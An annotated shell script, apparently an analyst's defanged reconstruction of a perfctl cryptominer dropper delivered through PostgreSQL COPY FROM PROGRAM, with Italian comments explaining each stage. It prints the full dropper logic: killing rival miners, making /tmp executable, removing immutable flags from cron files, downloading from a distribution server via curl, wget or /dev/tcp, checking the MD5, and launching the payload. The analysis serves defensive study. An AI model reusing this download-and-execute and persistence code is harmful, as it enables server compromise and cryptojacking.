#!/bin/false
# Dropper perfctl arrivato via PostgreSQL COPY ... FROM PROGRAM, 2026-12-08 19:28 UTC.
# SHA-256 originale: d5e229bed52a31897591fa479613bfca3de4fccb572db8cefdab6b8e912365cd
# Riformattato e commentato. URL e IP defanged, base64 sostituiti dal testo decodificato.
# NON ESEGUIRE: la prima riga (#!/bin/false) e gli indirizzi defanged lo rendono inerte.

# --- 1. solo x86_64 ---
uname -m | grep -q x86_64 || exit

# --- 2. senza root: elimina miner concorrenti ---
if [ "$(id -u)" -ne 0 ]; then
  kill -9 $(pgrep kdevtmpfsi) $(pgrep pppsssdm) $(pgrep cf94c8fd2) $(pgrep kerneldx) \
          $(pgrep pg_mem) $(pgrep kworker) $(pgrep postgres-system) $(pgrep curl) \
          $(pgrep postgres_dm) $(pgrep rumpostgreswk) $(pgrep kthreaddk) $(pgrep memory) \
          $(pgrep kinsing) $(pgrep wget) $(pgrep postgres-kernel) 2>&1
  for pid in /proc/[0-9]*; do
    pid=${pid##*/}
    result=$(ls -l /proc/$pid/exe)
    # /tmp/init e /tmp/mysql: solo messi in pausa
    if echo "$result" | grep -q -e '/tmp/init' -e '/tmp/mysql'; then kill -STOP $pid; continue; fi
    # eseguibili cancellati o in /tmp/systemd, /tmp/postgresql, rediserver: uccisi,
    # tranne i file propri (.perf.c, .b.bpn, .i.ipr, .p.psi, .r.rpk, .e.efm, .t.trf, .c.cst)
    if echo "$result" | grep -v -F .perf.c | grep -v -F -e .b.bpn -e .i.ipr -e .p.psi -e .r.rpk -e .e.efm -e .t.trf -e .c.cst \
       | grep -q -F -e '(deleted)' -e '/tmp/systemd' -e '/tmp/postgresql' -e 'rediserver'; then
      [ $$ -ne $pid ] && kill -9 $pid
    fi
  done
fi

# --- 3. prepara /tmp ---
[ -d /tmp ] || { mkdir /tmp; chmod 777 /tmp; }
rm -rf /tmp/systemd /tmp/postgresql /tmp/core.* 2>/dev/null
mount | grep ' /tmp ' | grep -q noexec && mount -o remount,exec /tmp
{ chattr -iua /tmp; chattr -R -ia /var/spool/cron; chattr -ia /etc/crontab; chattr -i /etc/ld.so.preload; } 2>/dev/null
mkdir -p /tmp/.perf.c /tmp/.xdiag

# --- 4. indirizzo nascosto (base64 decodificato; nell'originale passa da env EFF=53 YIC=74 FCM=169 GOC=58 sh) ---
# FCM.GOC.EFF.YIC = 169.58.53[.]74 -> scritto in /tmp/.xdiag/int/xppi. Ruolo non verificato.
grep -q -s ':' /tmp/.xdiag/int/xppi || { mkdir -p /tmp/.xdiag/int; echo -n "169.58.53[.]74:40208" > /tmp/.xdiag/int/xppi; }

# --- 5. variabili di campagna ---
[ -z "$AAZHDE" ] && export AAZHDE=localhost
if [ -n "$VEI" ]; then
  # aggiunge $VEI a un elenco separato da virgole in /tmp/.xdiag/vei, senza doppioni
  : # (logica di merge omessa: tr/sort -u/sed)
fi
unset VEI

im=/tmp/.install.pid34                       # lock di installazione
tf=/tmp/httpd                                # nome del binario sul disco
ua="curl/7.74.9"                             # User-Agent richiesto dal server
asz=11155383                                 # dimensione attesa
achk=088fcfc676ea316276a653dc5867a607        # MD5 atteso
dlu="hxxp://74.207.235[.]70/promocioni4.php" # server di distribuzione

# --- 6. già installato? ---
if [ -e /tmp/.xdiag/p ] && [ -d /proc/$(cat /tmp/.xdiag/p) ] && grep -qE 'az-v4.3' /tmp/.xdiag/ver; then
  echo "aa pr"; exit
elif grep -qi -e 44870 -e 63582 -e ':f85e' -e ':af46' /proc/net/tcp && grep -qE 'az-v4.3' /tmp/.xdiag/ver; then
  echo "aa pr"; exit                         # 0xAF46 = 44870, 0xF85E = 63582
fi

# --- 7. lock di 5 minuti ---
find /tmp -maxdepth 1 -type f -mmin +10 | grep -F '.install.pid' | xargs rm -f
[ -f $im ] && { echo "ins in progress"; exit; }
touch $im
nohup sh -c "sleep 300; rm -rf /tmp/.install.pid*" >/dev/null &

# --- 8. riusa una copia lasciata da un'infezione precedente (stessa dimensione) ---
rm -rf $tf
for f in $(find /dev/shm /tmp -maxdepth 2 -type f -size ${asz}c); do cp $f $tf && chmod -x $tf; break; done
rm -rf /tmp/.perf.c/*

# --- 9. download con tre metodi, sempre con User-Agent curl/7.74.9 ---
if [ -f $tf ] && md5sum $tf | grep -q $achk; then
  echo "down down"
else
  if   command -v curl >/dev/null && curl -A "$ua" -s -o $tf "$dlu"; then echo "c - dl ok"
  elif command -v wget >/dev/null && wget -U "$ua" -q -O $tf "$dlu"; then echo "w - dl ok"
  elif command -v bash >/dev/null && __dx "$dlu" > $tf && md5sum $tf | grep -q $achk; then echo "b - dl ok"
  else echo "dl error"
  fi
  # copia con nome casuale di 14 lettere, per il punto 8 della prossima volta
  rndf=$(timeout 5 cat /dev/urandom | tr -dc 'a-zA-Z' | fold -w 14 | head -1)
  cp $tf /dev/shm/$rndf || cp $tf /tmp/$rndf
fi

# __dx (base64 decodificato): GET HTTP/1.0 scritto a mano su /dev/tcp, salta gli header.
# Bug: la porta viene letta dopo averla tolta dall'host e finisce in POST, non in PORT -> sempre porta 80.
__dx() {
  HOST=$(echo "$1" | sed 's;http://;;' | cut -d/ -f1)
  DOC=/$(echo "$1" | sed 's;http://;;' | cut -d/ -f2-)
  PORT=80
  exec 3<>/dev/tcp/${HOST}/$PORT
  printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: curl/7.74.9\r\n\r\n' "$DOC" "$HOST" >&3
  (while read line; do [ "$line" = $'\r' ] && break; done && cat) <&3
  exec 3>&-
}

# --- 10. avvio solo se dimensione e MD5 coincidono ---
if [ -f $tf ] && ls -l $tf | grep -q -w $asz && md5sum $tf | grep -q $achk; then
  { pkill -9 perfctl; killall -9 perfctl; } 2>/dev/null   # sostituisce una versione precedente
  chmod +x $tf
  PATH=/tmp:$PATH
  [ -f /tmp/.xdiag/p ] && kill -9 $(cat /tmp/.xdiag/p)
  KRI=kr httpd >/dev/null 2>&1 &
  sleep 5
else
  rm -f $tf
fi
rm -f $im
